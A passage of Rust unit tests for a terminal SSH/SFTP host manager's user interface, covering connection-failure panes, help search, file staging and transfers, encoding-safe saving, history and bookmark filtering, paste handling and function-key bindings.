        let fail = |app: &mut App| {
            app.handle_async_event(AppEvent::SftpConnected {
                pane: SftpPane::Remote,
                attempt_id: app.sftp.connect_gen,
                alias: "staging".into(),
                target: route::SshTarget::new("staging"),
                port: 22,
                user: None,
                initial_path: Some("/srv".into()),
                allow_interactive_retry: false,
                result: Err("No route to host".into()),
            });
        };
        app.sftp.connecting = true;
        app.sftp.remote_alias = Some("staging".into());
        fail(&mut app);
        assert!(app.sftp.is_dual_pane());
        assert_eq!(app.sftp.active_pane, SftpPane::Remote);
        let failure = app.sftp.pane_failure(SftpPane::Remote).unwrap();
        assert_eq!(failure.message, "No route to host");

        // Enter tries again, and asks for the same directory.
        press(&mut app, KeyCode::Enter);
        assert!(app.sftp.connecting && app.sftp.remote_failure.is_none());
        fail(&mut app);
        let again = app.sftp.pane_failure(SftpPane::Remote).unwrap();
        assert_eq!(again.initial_path.as_deref(), Some("/srv"));

        // Esc closes it, and the second local pane can still be opened.
        press(&mut app, KeyCode::Esc);
        assert!(!app.sftp.is_dual_pane());
        assert_eq!(app.active_tab, ActiveTab::Sftp);
        app.sftp.connecting = true;
        app.sftp.remote_alias = Some("staging".into());
        fail(&mut app);
        press(&mut app, KeyCode::Char('p'));
        assert!(app.sftp.is_local_dual_pane());
    }

    #[test]
    fn help_is_searched_and_esc_shows_everything_first() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        press(&mut app, KeyCode::Char('?'));
        for c in "/quit".chars() {
            press(&mut app, KeyCode::Char(c));
        }
        assert!(matches!(&app.modal, Modal::Help(help) if help.query == "quit" && help.typing));
        press(&mut app, KeyCode::Enter);
        press(&mut app, KeyCode::Char('j'));
        assert!(matches!(&app.modal, Modal::Help(help) if help.query == "quit" && !help.typing));
        press(&mut app, KeyCode::Esc);
        assert!(matches!(&app.modal, Modal::Help(help) if help.query.is_empty()));
        press(&mut app, KeyCode::Esc);
        assert!(matches!(app.modal, Modal::None));
    }

    #[test]
    fn c_is_the_transfer_key_shown_and_u_still_works() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        let kb = &app.settings.keybindings;
        assert_eq!(kb.label_for(ActionId::FilesTransfer), "c");

        app.open_local_files(dir.path().to_path_buf(), None);
        for key in ['c', 'u'] {
            app.set_info("");
            press(&mut app, KeyCode::Char(key));
            assert!(app.status.text.contains("Connect to a host"), "{key}");
        }
    }

    #[test]
    fn background_results_leave_the_user_where_they_are() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.sftp.connecting = true;
        press(&mut app, KeyCode::Char('j'));
        assert!(!app.sftp.used_while_connecting, "still in the Hosts tab");
        app.active_tab = ActiveTab::Sftp;
        press(&mut app, KeyCode::Char('j'));
        assert!(app.sftp.used_while_connecting);

        let mut editor = MiniEditor::from_bytes(
            "notes".into(),
            EditorTarget::LocalFile(dir.path().join("notes")),
            b"",
        )
        .unwrap();
        editor.handle_key(KeyEvent::new(KeyCode::Char('z'), KeyModifiers::NONE), 20);
        app.modal = Modal::MiniEditor(Box::new(editor));
        app.handle_async_event(AppEvent::SftpConnected {
            pane: SftpPane::Remote,
            attempt_id: app.sftp.connect_gen,
            alias: "staging".into(),
            target: route::SshTarget::new("staging"),
            port: 22,
            user: None,
            initial_path: None,
            allow_interactive_retry: true,
            result: Err(concat!(
                "WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!\n",
                "Offending ED25519 key in /home/x/.ssh/known_hosts:12\n",
                "Host key verification failed.",
            )
            .into()),
        });
        let Modal::MiniEditor(editor) = &app.modal else {
            panic!("the unsaved text was replaced by another dialog");
        };
        assert_eq!(editor.content().trim_end(), "z");
        assert!(
            app.status.text.contains("Host key changed for 'staging'"),
            "{}",
            app.status.text
        );
    }

    #[test]
    fn going_up_leaves_the_cursor_on_the_directory_just_left() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        for name in ["alpha", "beta/inner", "gamma"] {
            std::fs::create_dir_all(dir.path().join("tree").join(name)).unwrap();
        }
        let tree = dir.path().join("tree");
        app.active_tab = ActiveTab::Sftp;
        app.sftp.local_dir = tree.clone();
        app.sftp.refresh_local().unwrap();
        let selected = |app: &App| app.sftp.selected_local().unwrap().name.clone();

        let beta = |e: &&FileEntry| e.name == "beta";
        app.sftp.local_selected = app
            .sftp
            .local_entries
            .iter()
            .position(|e| beta(&e))
            .unwrap();
        press(&mut app, KeyCode::Enter);
        assert_eq!(app.sftp.local_dir, tree.join("beta"));
        assert_eq!(selected(&app), "..");
        press(&mut app, KeyCode::Backspace);
        assert_eq!(
            (app.sftp.local_dir == tree, &*selected(&app)),
            (true, "beta")
        );

        // The same through `..`.
        press(&mut app, KeyCode::Enter);
        press(&mut app, KeyCode::Enter);
        assert_eq!(
            (app.sftp.local_dir == tree, &*selected(&app)),
            (true, "beta")
        );

        // A directory that is gone: stay where we are.
        std::fs::remove_dir_all(tree.join("beta")).unwrap();
        press(&mut app, KeyCode::Enter);
        assert_eq!(
            (app.sftp.local_dir == tree, &*selected(&app)),
            (true, "beta")
        );
        assert_eq!(app.status.level, StatusLevel::Error);

        // On a host, the listing arrives later.
        app.sftp.remote_alias = Some("staging".into());
        app.sftp.remote_dir = "/srv/web".into();
        let entry = |name: &str| FileEntry {
            name: name.into(),
            path: format!("/srv/{name}"),
            ..app.sftp.local_entries[1].clone()
        };
        let entries = vec![entry("api"), entry("db"), entry("web")];
        app.handle_async_event(AppEvent::RemoteDirLoaded {
            pane: SftpPane::Remote,
            path: "/srv".into(),
            result: Ok((entries, Vec::new())),
        });
        assert_eq!(app.sftp.remote_dir, "/srv");
        assert_eq!(app.sftp.selected_remote().unwrap().name, "web");
    }

    #[test]
    fn results_from_a_host_left_behind_do_not_reach_the_new_one() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.active_tab = ActiveTab::Sftp;
        app.sftp.remote_alias = Some("api-prod".into());
        app.sftp.remote_dir = "/srv/api".into();
        let from_staging = |event| AppEvent::FromHost {
            connection: u64::MAX,
            alias: "staging".into(),
            event: Box::new(event),
        };

        app.handle_async_event(from_staging(AppEvent::RemoteDirLoaded {
            pane: SftpPane::Remote,
            path: "/tmp".into(),
            result: Ok((Vec::new(), Vec::new())),
        }));
        assert_eq!(app.sftp.remote_dir, "/srv/api");

        let target = EditorTarget::RemoteSftp {
            remote_path: "/etc/app.conf".into(),
            host_alias: "staging".into(),
            is_prod: false,
        };
        let editor = MiniEditor::from_bytes("app.conf".into(), target, b"x").unwrap();
        app.handle_async_event(from_staging(AppEvent::RemoteMiniEditorReady {
            result: Ok(Box::new(editor)),
        }));
        assert!(matches!(app.modal, Modal::None));

        // What was asked for and done there is still reported, with the name of the host.
        app.sftp.local_marked.insert("/tmp/next.txt".into());
        app.sftp.transfer_cancel = Some(Arc::new(AtomicBool::new(false)));
        app.handle_async_event(AppEvent::TransferFinished {
            connection: u64::MAX,
            alias: "staging".into(),
            direction: TransferDirection::Upload,
            result: Ok("Uploaded 'a.txt' -> /tmp".into()),
        });
        assert_eq!(app.status.text, "staging: Uploaded 'a.txt' -> /tmp");
        assert!(app.sftp.transfer_cancel.is_none());
        assert_eq!(app.sftp.local_marked.len(), 1);
    }

    #[test]
    fn text_the_file_encoding_lacks_is_not_saved() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("vieux.conf");
        std::fs::write(&path, b"# r\xe9seau\n").unwrap();
        let mut app = two_hosts(dir.path());
        let mut editor = MiniEditor::from_bytes(
            "vieux.conf".into(),
            EditorTarget::LocalFile(path.clone()),
            &std::fs::read(&path).unwrap(),
        )
        .unwrap();
        let mut type_and_save = |app: &mut App, c| {
            editor.handle_key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::NONE), 20);
            app.save_mini_editor(&mut editor);
            editor.dirty
        };

        assert!(!type_and_save(&mut app, 'à'));
        assert_eq!(std::fs::read(&path).unwrap(), b"\xe0# r\xe9seau\n");
        assert!(type_and_save(&mut app, '→'));
        assert!(
            app.status.text.contains("Windows-1252"),
            "{}",
            app.status.text
        );
        assert_eq!(std::fs::read(&path).unwrap(), b"\xe0# r\xe9seau\n");
    }

    #[test]
    fn history_and_bookmarks_typing_never_hijacks_or_silently_deletes() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        app.history.entries.clear();
        app.history
            .entries
            .push(crate::config::history::HistoryEntry {
                alias: "db-prod".into(),
                user: Some("postgres".into()),
                kind: ConnectionKind::Ssh,
                tmux_session: None,
                timestamp: 1_700_000_000,
            });
        app.history
            .entries
            .push(crate::config::history::HistoryEntry {
                alias: "frontend".into(),
                user: None,
                kind: ConnectionKind::Ssh,
                tmux_session: None,
                timestamp: 1_700_000_001,
            });

        // Open History and type "db-prod" (starts with 'd', previously deleted top entry silently!).
        app.open_history_modal();
        for c in "db-prod".chars() {
            press(&mut app, KeyCode::Char(c));
        }
        assert_eq!(app.history.entries.len(), 2, "typing 'd' must never delete");
        assert!(matches!(
            &app.modal,
            Modal::History(s) if s.query == "db-prod" && s.confirm_delete.is_none()
        ));

        // Esc clears filter first instead of closing immediately; second Esc closes.
        press(&mut app, KeyCode::Esc);
        assert!(matches!(&app.modal, Modal::History(s) if s.query.is_empty()));

        // Ctrl+D asks for confirmation and does not delete until 'y'.
        app.handle_key(KeyEvent::new(KeyCode::Char('d'), KeyModifiers::CONTROL));
        assert_eq!(app.history.entries.len(), 2);
        assert!(matches!(
            &app.modal,
            Modal::History(s) if s.confirm_delete == Some(0)
        ));
        press(&mut app, KeyCode::Char('n'));
        assert_eq!(app.history.entries.len(), 2);
        assert!(matches!(
            &app.modal,
            Modal::History(s) if s.confirm_delete.is_none()
        ));

        // Ctrl+D then 'y' deletes the entry.
        app.handle_key(KeyEvent::new(KeyCode::Char('d'), KeyModifiers::CONTROL));
        press(&mut app, KeyCode::Char('y'));
        assert_eq!(app.history.entries.len(), 1);

        // Esc with empty query closes History.
        press(&mut app, KeyCode::Esc);
        assert!(matches!(app.modal, Modal::None));

        // Bookmarks: typing "deploy" or "app" filters instead of triggering Delete/Add/Edit.
        app.bookmarks.bookmarks.clear();
        app.bookmarks.bookmarks.push(Bookmark {
            name: "deploy".into(),
            path: "/srv/deploy".into(),
            scope: BookmarkScope::Local,
        });
        app.open_bookmarks_modal();
        for c in "deploy".chars() {
            press(&mut app, KeyCode::Char(c));
        }
        assert!(matches!(
            &app.modal,
            Modal::Bookmarks(s) if s.query == "deploy"
        ));
        // Ctrl+U clears the filter query.
        app.handle_key(KeyEvent::new(KeyCode::Char('u'), KeyModifiers::CONTROL));
        assert!(matches!(&app.modal, Modal::Bookmarks(s) if s.query.is_empty()));
        // Ctrl+D opens Confirm modal rather than deleting immediately.
        app.handle_key(KeyEvent::new(KeyCode::Char('d'), KeyModifiers::CONTROL));
        assert!(matches!(app.modal, Modal::Confirm { .. }));
    }

    #[test]
    fn remapped_keybinding_disables_old_default_key() {
        let mut app = App::new(Some(PathBuf::from("/tmp/ethyr-test-remap-ssh"))).unwrap();
        let validated = crate::config::settings::parse_and_validate_str(
            Path::new("/tmp/ethyr-test-remap.toml"),
            "[keybindings.hosts]\nmanage = \"z\"\n",
        )
        .unwrap();
        app.apply_validated_config(&validated);

        // Old default 'h' must NOT open the window anymore.
        app.handle_key(KeyEvent::new(KeyCode::Char('h'), KeyModifiers::NONE));
        assert!(matches!(app.modal, Modal::None));

        // New custom binding 'z' opens it.
        app.handle_key(KeyEvent::new(KeyCode::Char('z'), KeyModifiers::NONE));
        assert!(matches!(app.modal, Modal::HostManage(_)));
    }

    #[test]
    fn bracketed_paste_handles_multiline_editor_and_sanitizes_single_line_inputs() {
        let mut app = App::new(Some(PathBuf::from("/tmp/ethyr-test-paste-ssh"))).unwrap();

        // In normal Hosts tab without search active, paste does not trigger shortcuts like 'q' or 'a'.
        app.handle_paste("qa!d\n");
        assert!(!app.should_quit);
        assert!(matches!(app.modal, Modal::None));

        // In Input modal, newlines are flattened to spaces and trailing newline is stripped.
        app.modal = Modal::input("Test", "Prompt", "", InputAction::SelectPattern);
        app.handle_paste("hello\r\nworld\n");
        match &app.modal {
            Modal::Input(s) => assert_eq!(s.value, "hello world"),
            _ => panic!("expected Input modal"),
        }

        // In MiniEditor, multi-line paste inserts lines verbatim without firing shortcuts.
        let ed = MiniEditor::from_bytes(
            "test.txt".to_string(),
            EditorTarget::LocalFile(PathBuf::from("/tmp/test.txt")),
            b"start:",
        )
        .unwrap();
        app.modal = Modal::MiniEditor(Box::new(ed));
        app.handle_paste("line1\nline2\n");
        match &app.modal {
            Modal::MiniEditor(ed) => {
                assert_eq!(ed.lines[0], "line1");
                assert_eq!(ed.lines[1], "line2");
                assert_eq!(ed.lines[2], "start:");
            }
            _ => panic!("expected MiniEditor modal"),
        }
    }

    #[test]
    fn palette_switches_to_files_tab_for_files_actions_and_uses_right_local_header() {
        let left_dir = tempfile::tempdir().unwrap();
        let right_dir = tempfile::tempdir().unwrap();
        let mut app = App::new(Some(PathBuf::from("/tmp/ethyr-test-palette-ssh"))).unwrap();
        app.active_tab = ActiveTab::Hosts;
        app.execute_action(ActionId::FilesToggleHidden);
        assert_eq!(app.active_tab, ActiveTab::Sftp);

        // Dual-pane local right pane target_header must display right_local_dir.
        app.sftp.local_dir = left_dir.path().to_path_buf();
        app.sftp.right_local_dir = right_dir.path().to_path_buf();
        app.sftp.local_dual_pane = true;
        app.sftp.active_pane = SftpPane::Remote;
        app.open_command_palette();
        match &app.modal {
            Modal::Palette(p) => {
                assert_eq!(
                    p.target_header.as_deref(),
                    Some(right_dir.path().to_string_lossy().as_ref())
                );
            }
            _ => panic!("expected Palette modal"),
        }
    }

    #[test]
    fn r1_r3_r4_r5_r6_and_p1_safety_and_ux_regressions() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = dir.path().join("ssh_config");
        std::fs::write(
            &cfg,
            "# tags: prod\nHost alpha\n    HostName 192.0.2.1\n\nHost beta\n    HostName 192.0.2.2\n",
        )
        .unwrap();

        // P1: lazy local Files init for CLI skips directory listing until ensure_local_files_loaded().
        let mut lazy_app = App::new_with_local_init(Some(cfg.clone()), false).unwrap();
        assert!(!lazy_app.sftp.local_loaded);
        assert!(lazy_app.sftp.local_entries.is_empty());
        lazy_app.ensure_local_files_loaded();
        assert!(lazy_app.sftp.local_loaded);

        let mut app = App::new(Some(cfg)).unwrap();

        // R1: duplicate destination names inside a staged/panelized batch must be rejected before writing.
        let a_dir = dir.path().join("a");
        let b_dir = dir.path().join("b");
        let out_dir = dir.path().join("out");
        std::fs::create_dir_all(&a_dir).unwrap();
        std::fs::create_dir_all(&b_dir).unwrap();
        std::fs::create_dir_all(&out_dir).unwrap();
        let a_cfg = a_dir.join("config");
        let b_cfg = b_dir.join("config");
        std::fs::write(&a_cfg, "from-a").unwrap();
        std::fs::write(&b_cfg, "from-b").unwrap();
        app.sftp.local_dir = a_dir.clone();
        app.sftp.right_local_dir = out_dir.clone();
        app.sftp.local_dual_pane = true;
        app.sftp.active_pane = SftpPane::Local;
        app.sftp.local_staged = vec![
            FileEntry {
                name: "config".into(),
                path: a_cfg.to_string_lossy().into_owned(),
                is_dir: false,
                is_symlink: false,
                is_parent: false,
                is_hidden_summary: false,
                size: 6,
                disk_usage: None,
                mode: 0o644,
                permissions: "-rw-r--r--".into(),
                modified: None,
            },
            FileEntry {
                name: "config".into(),
                path: b_cfg.to_string_lossy().into_owned(),
                is_dir: false,
                is_symlink: false,
                is_parent: false,
                is_hidden_summary: false,
                size: 6,
                disk_usage: None,
                mode: 0o644,
                permissions: "-rw-r--r--".into(),
                modified: None,
            },
        ];
        app.transfer_staged(false, TransferOp::Move);
        assert!(
            app.status.text.contains("duplicate destination name"),
            "{}",
            app.status.text
        );
        assert!(a_cfg.exists() && b_cfg.exists() && !out_dir.join("config").exists());

        // R4: stale SftpConnected response with outdated attempt_id is ignored.
        app.sftp.connect_gen = 5;
        app.sftp.remote_alias = Some("beta".into());
        app.sftp.connecting = true;
        app.handle_async_event(AppEvent::SftpConnected {
            pane: SftpPane::Remote,
            attempt_id: 4,
            alias: "alpha".into(),
            target: route::SshTarget::new("alpha"),
            port: 22,
            user: None,
            initial_path: None,
            allow_interactive_retry: false,
            result: Err("stale error from alpha".into()),
        });
        assert_eq!(app.sftp.remote_alias.as_deref(), Some("beta"));
        assert!(app.sftp.connecting);
        assert!(!app.status.text.contains("stale error"));

        // R3: DeleteAction::RemoteEntries refuses when active host alias differs.
        app.sftp.remote_alias = Some("beta".into());
        app.execute_confirm_action(DeleteAction::RemoteEntries {
            pane: SftpPane::Remote,
            connection: Some(99),
            alias: "alpha".into(),
            entries: vec![("/tmp/secret".into(), "secret".into())],
        });
        assert!(
            app.status.text.contains("No active SFTP session")
                || app.status.text.contains("Refused remote delete"),
            "{}",
            app.status.text
        );

        // R5: Snippets MarkedHosts with zero marked hosts must NOT fall back to cursor host.
        app.marked_hosts.clear();
        app.snippet_scope = SnippetScope::MarkedHosts;
        assert!(app.snippet_target_hosts().is_empty());
        app.trigger_run_snippet();
        assert!(
            app.status.text.contains("No marked hosts"),
            "{}",
            app.status.text
        );

        // R6: FileActionPicker Enter on a non-matching filter does NOT run an ad-hoc shell command.
        app.modal = Modal::FileActionPicker(FileActionPickerState {
            query: "definitely_no_snippet_matches_xyz".into(),
            selected: 0,
            show_all_ext: true,
            ctx: crate::ssh::snippets::FileActionContext {
                is_remote: false,
                host_alias: None,
                ssh_target: None,
                dir: dir.path().to_string_lossy().into_owned(),
                other_dir: None,
                primary_path: a_cfg.to_string_lossy().into_owned(),
                primary_name: "config".into(),
                files: vec![a_cfg.to_string_lossy().into_owned()],
            },
        });
        app.handle_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE));
        assert!(
            matches!(app.modal, Modal::FileActionPicker(_)),
            "modal must remain open instead of executing unmatched filter"
        );
        assert!(
            app.status.text.contains("prefix with '!'"),
            "{}",
            app.status.text
        );

        // P1: Ctrl+P works while Modal::Help is open.
        app.modal = Modal::Help(Default::default());
        app.handle_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::CONTROL));
        assert!(matches!(app.modal, Modal::Palette(_)));
        app.modal = Modal::None;

        // P1: Pinning a host keeps the cursor on that host even when it moves to the top.
        app.active_tab = ActiveTab::Hosts;
        app.host_selected = 1; // "beta"
        assert_eq!(app.selected_host().map(|h| h.alias.as_str()), Some("beta"));
        app.execute_action(ActionId::HostPin);
        assert_eq!(
            app.selected_host().map(|h| h.alias.as_str()),
            Some("beta"),
            "cursor must follow the pinned host"
        );
        // Clean up pin state from local_state if saved in test env
        app.local_state.pinned.remove("beta");
    }

    #[test]
    fn staging_basket_follows_active_pane_in_single_local_dual_local_and_dual_remote() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = dir.path().join("ssh_config");
        std::fs::write(
            &cfg,
            "Host srv-a\n    HostName 192.0.2.10\nHost srv-b\n    HostName 192.0.2.20\n",
        )
        .unwrap();
        let dir_a = dir.path().join("dir_a");
        let dir_b = dir.path().join("dir_b");
        std::fs::create_dir_all(&dir_a).unwrap();
        std::fs::create_dir_all(&dir_b).unwrap();
        std::fs::write(dir_a.join("hello.txt"), "hello").unwrap();

        let mut app = App::new(Some(cfg)).unwrap();
        app.active_tab = ActiveTab::Sftp;
        app.sftp.local_dir = dir_a.clone();
        app.sftp.refresh_local().unwrap();

        // 1) Single-pane local: stage in dir_a, cd to dir_b -> Ctrl+T targets dir_b (LocalToCurrent).
        let file_idx = app
            .sftp
            .visible_local_entries()
            .iter()
            .position(|e| e.name == "hello.txt")
            .unwrap();
        app.sftp.local_selected = file_idx;
        app.toggle_stage_active();
        assert_eq!(app.sftp.local_staged.len(), 1);
        app.sftp.local_dir = dir_b.clone();
        app.sftp.refresh_local().unwrap();
        app.open_staging_modal();
        assert!(matches!(
            app.modal,
            Modal::Staging(StagingModalState {
                is_remote: false,
                ..
            })
        ));
        assert_eq!(
            app.staging_destination_label(false).as_deref(),
            Some(dir_b.display().to_string().as_str())
        );
        let state = app
            .prepare_transfer_for_items(TransferOp::Copy, false, app.sftp.local_staged.clone())
            .unwrap();
        assert_eq!(state.direction, TransferDirection::LocalToCurrent);

        // 2) Local <-> Local dual-pane: stage on Left (dir_a), switch to Right (dir_b) -> targets Right.
        app.sftp.local_staged.clear();
        app.sftp.local_dir = dir_a.clone();
        app.sftp.enable_local_dual_pane().unwrap();
        app.sftp.right_local_dir = dir_b.clone();
        app.sftp.refresh_all_local().unwrap();
        app.sftp.active_pane = SftpPane::Local;
        let idx = app
            .sftp
            .visible_local_entries()
            .iter()
            .position(|e| e.name == "hello.txt")
            .unwrap();
        app.sftp.local_selected = idx;
        app.toggle_stage_active();
        assert_eq!(app.sftp.last_staged_pane, Some(SftpPane::Local));

        // Switch pane to Right -> basket follows and targets active pane (dir_b)!
        app.sftp.active_pane = SftpPane::Remote;
        assert_eq!(
            app.staging_destination_label(false).as_deref(),
            Some(dir_b.display().to_string().as_str())
        );
        let state = app
            .prepare_transfer_for_items(TransferOp::Copy, false, app.sftp.local_staged.clone())
            .unwrap();
        assert_eq!(state.direction, TransferDirection::LocalLeftToRight);

        // 3) PaneHostPicker lists all configured hosts (and Local option when pane is remote).
        app.open_pane_host_picker();
        match &app.modal {
            Modal::PaneHostPicker(p) => {
                let choices = app.pane_host_picker_entries(p);
                assert!(
                    choices
                        .iter()
                        .any(|c| c.as_ref().is_some_and(|h| h.alias == "srv-a"))
                );
                assert!(
                    choices
                        .iter()
                        .any(|c| c.as_ref().is_some_and(|h| h.alias == "srv-b"))
                );
            }
            _ => panic!("expected PaneHostPicker modal"),
        }
    }

    #[test]
    fn a_message_about_something_in_progress_ends_with_it() {
        let dir = tempfile::tempdir().unwrap();
        let mut app = two_hosts(dir.path());
        let aliases: Vec<String> = app.hosts.iter().map(|h| h.alias.clone()).collect();
        for alias in &aliases {
            app.pings.insert(alias.clone(), PingStatus::Checking);
        }
        app.set_info("Pinging 2 host(s)...");
        let answers = [PingStatus::Online(3), PingStatus::Offline("refused".into())];
        for (alias, status) in aliases.into_iter().zip(answers) {
            assert_eq!(app.status.text, "Pinging 2 host(s)...");
            app.handle_async_event(AppEvent::PingResult { alias, status });
        }
        assert_eq!(app.status.text, "1 of 2 host(s) answered");

        let target = EditorTarget::LocalFile(dir.path().join("app.yml"));
        let editor = MiniEditor::from_bytes("app.yml".into(), target, b"a: 1").unwrap();
        app.set_info(super::editor::loading_message("app.yml"));
        app.handle_async_event(AppEvent::RemoteMiniEditorReady {
            result: Ok(Box::new(editor)),
        });
        assert!(matches!(app.modal, Modal::MiniEditor(_)));
        assert_eq!(app.status.text, "");
    }

    #[test]
    fn a_message_goes_once_it_was_read_and_the_user_goes_on() {
        let dir = tempfile::tempdir().unwrap();
        let config = dir.path().join("config");
        std::fs::write(&config, "Host web\n").unwrap();
        let mut app = App::new(Some(config)).unwrap();
        let after = |app: &mut App, seconds| {
            app.status_since = Instant::now() - Duration::from_secs(seconds);
            app.on_tick();
            assert!(!app.status.text.is_empty(), "nobody was there to read it");
            press(app, KeyCode::Down);
            app.status.text.clone()
        };

        app.set_success("Copied 300 files");
        assert_eq!(after(&mut app, 1), "Copied 300 files");
        app.set_success("Copied 300 files");
        assert_eq!(after(&mut app, 60), "");
        // The answer is still to come.
        app.set_info("Fetching all Git remotes…");
        assert_eq!(after(&mut app, 60), "Fetching all Git remotes…");
        app.set_error("No such host");
        assert_eq!(after(&mut app, 60), "No such host");
    }

    #[test]
    fn function_keys_option_b_cover_global_tabs_editor_and_preview() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("sample.txt");
        std::fs::write(&file, "alpha\nbeta\nalpha\n").unwrap();
        let mut app = two_hosts(dir.path());
        app.sftp.local_dir = dir.path().to_path_buf();
        app.sftp.refresh_local().unwrap();

        // F1 toggles Help; F7 opens Command Palette even from Help.
        press(&mut app, KeyCode::F(1));
        assert!(matches!(app.modal, Modal::Help(_)));
        press(&mut app, KeyCode::F(7));
        assert!(matches!(app.modal, Modal::Palette(_)));
        press(&mut app, KeyCode::Esc);
        assert!(matches!(app.modal, Modal::None));

        // F1 opens and closes Help.
        press(&mut app, KeyCode::F(1));
        assert!(matches!(app.modal, Modal::Help(_)));
        press(&mut app, KeyCode::F(1));
        assert!(matches!(app.modal, Modal::None));

        // F8 cycles theme; 'T' is free and does not cycle theme.
        let initial_theme = app.active_theme();
        app.handle_key(KeyEvent::new(KeyCode::Char('T'), KeyModifiers::SHIFT));
        assert_eq!(app.active_theme(), initial_theme);
        press(&mut app, KeyCode::F(8));
        assert_ne!(app.active_theme(), initial_theme);

        // F9 opens Settings.
        press(&mut app, KeyCode::F(9));
        assert!(matches!(app.modal, Modal::Settings(_)));
        press(&mut app, KeyCode::Esc);

        // Hosts tab: F6 toggles Inspector, F4 edits selected host.
        app.active_tab = ActiveTab::Hosts;
        let insp = app.show_inspector;
        press(&mut app, KeyCode::F(6));
        assert_eq!(app.show_inspector, !insp);
        press(&mut app, KeyCode::F(4));
        assert!(matches!(app.modal, Modal::HostForm(_)));
        press(&mut app, KeyCode::Esc);

        // Files tab: F6 toggles dual-pane; 'r' and F2 open Rename; F4 opens MiniEditor.
        app.active_tab = ActiveTab::Sftp;
        assert!(!app.sftp.local_dual_pane);
        press(&mut app, KeyCode::F(6));
        assert!(app.sftp.local_dual_pane);
        press(&mut app, KeyCode::F(6));
        assert!(!app.sftp.local_dual_pane);

        let idx = app
            .sftp
            .visible_local_entries()
            .iter()
            .position(|e| e.name == "sample.txt")
            .unwrap();
        app.sftp.local_selected = idx;

        press(&mut app, KeyCode::Char('r'));
        assert!(matches!(
            app.modal,
            Modal::Input(InputModalState {
                action: InputAction::RenameLocal { .. },
                ..
            })
        ));
        press(&mut app, KeyCode::Esc);

        press(&mut app, KeyCode::F(2));
        assert!(matches!(
            app.modal,
            Modal::Input(InputModalState {
                action: InputAction::RenameLocal { .. },
                ..
            })
        ));
        press(&mut app, KeyCode::Esc);

        // F4 opens MiniEditor; F1 lists its keys over it; F3/Shift+F3 navigate search.
        press(&mut app, KeyCode::F(4));
        assert!(matches!(app.modal, Modal::MiniEditor(_)));
        press(&mut app, KeyCode::F(1));
        assert!(app.window_help.is_some() && matches!(app.modal, Modal::MiniEditor(_)));
        press(&mut app, KeyCode::Esc);
        assert!(app.window_help.is_none() && matches!(app.modal, Modal::MiniEditor(_)));
        // F3 with empty last_search opens search bar, then F3 / Shift+F3 jump between matches.
        press(&mut app, KeyCode::F(3));
        for ch in "alpha".chars() {
            press(&mut app, KeyCode::Char(ch));
        }
        press(&mut app, KeyCode::Esc);
        press(&mut app, KeyCode::F(3));
        let after_next = match &app.modal {
            Modal::MiniEditor(ed) => ed.cursor_row,
            _ => panic!("expected MiniEditor"),
        };
        app.handle_key(KeyEvent::new(KeyCode::F(3), KeyModifiers::SHIFT));
        let after_prev = match &app.modal {
            Modal::MiniEditor(ed) => ed.cursor_row,
            _ => panic!("expected MiniEditor"),
        };
        assert_ne!(after_next, after_prev);
        press(&mut app, KeyCode::Esc);
        assert!(matches!(app.modal, Modal::None));

        // Preview modal: F3/Shift+F3 navigate matches, F4 jumps to MiniEditor.
        press(&mut app, KeyCode::Char('v'));
        assert!(matches!(app.modal, Modal::FilePreview(_)));
        press(&mut app, KeyCode::F(3));
        for ch in "alpha".chars() {
            press(&mut app, KeyCode::Char(ch));
        }
        press(&mut app, KeyCode::Enter);
        press(&mut app, KeyCode::F(3));
        let preview_next = match &app.modal {
            Modal::FilePreview(p) => p.match_cursor,
            _ => panic!("expected FilePreview"),
        };
        app.handle_key(KeyEvent::new(KeyCode::F(3), KeyModifiers::SHIFT));
        let preview_prev = match &app.modal {
            Modal::FilePreview(p) => p.match_cursor,
            _ => panic!("expected FilePreview"),
        };
        assert_ne!(preview_next, preview_prev);
        press(&mut app, KeyCode::F(4));
        assert!(matches!(app.modal, Modal::MiniEditor(_)));
        press(&mut app, KeyCode::Esc);

        // Snippets tab: F4 opens snippet editor.
        app.active_tab = ActiveTab::Snippets;
        press(&mut app, KeyCode::F(4));
        assert!(matches!(app.modal, Modal::SnippetForm(_)));
    }
    #[cfg(unix)]
    #[test]
    fn the_basket_names_files_from_the_repository_even_through_a_link() {
        let dir = tempfile::tempdir().unwrap();
        let link = dir.path().join("link");
        std::fs::create_dir_all(dir.path().join("repo/src")).unwrap();
        std::fs::create_dir(dir.path().join("repo-old")).unwrap();
        std::os::unix::fs::symlink(dir.path().join("repo"), &link).unwrap();
        let status = std::process::Command::new("git")
            .args(["init", "-q"])
            .arg(&link)
            .status()
            .unwrap();
        assert!(status.success());
        let entry = |path: PathBuf| {
            std::fs::write(&path, "one\n").unwrap();
            FileEntry {
                name: path.file_name().unwrap().to_string_lossy().into_owned(),
                path: path.to_string_lossy().into_owned(),
                is_dir: false,
                is_symlink: false,
                is_parent: false,
                is_hidden_summary: false,
                size: 4,
                disk_usage: None,
                mode: 0o644,
                permissions: "-rw-r--r--".into(),
                modified: None,
            }
        };
        let old = entry(dir.path().join("repo-old/x.rs"));
        let cfg = dir.path().join("config");
        std::fs::write(&cfg, "Host web\n").unwrap();
        let mut app = App::new(Some(cfg)).unwrap();
        app.sftp.local_dir = link.join("src");
        app.sftp.local_git = crate::git::fetch_local_git_radar_blocking(&app.sftp.local_dir);
        // `app.rs` was put in the basket from the directory above.
        app.sftp.local_staged = vec![
            entry(link.join("src/a.rs")),
            entry(link.join("app.rs")),
            old.clone(),
        ];
        let refs = |app: &App, is_remote| {
            let (base, paths) = app.basket_paths(is_remote);
            crate::git::build_ai_at_paths(&paths, &base)
        };
        assert_eq!(
            refs(&app, false),
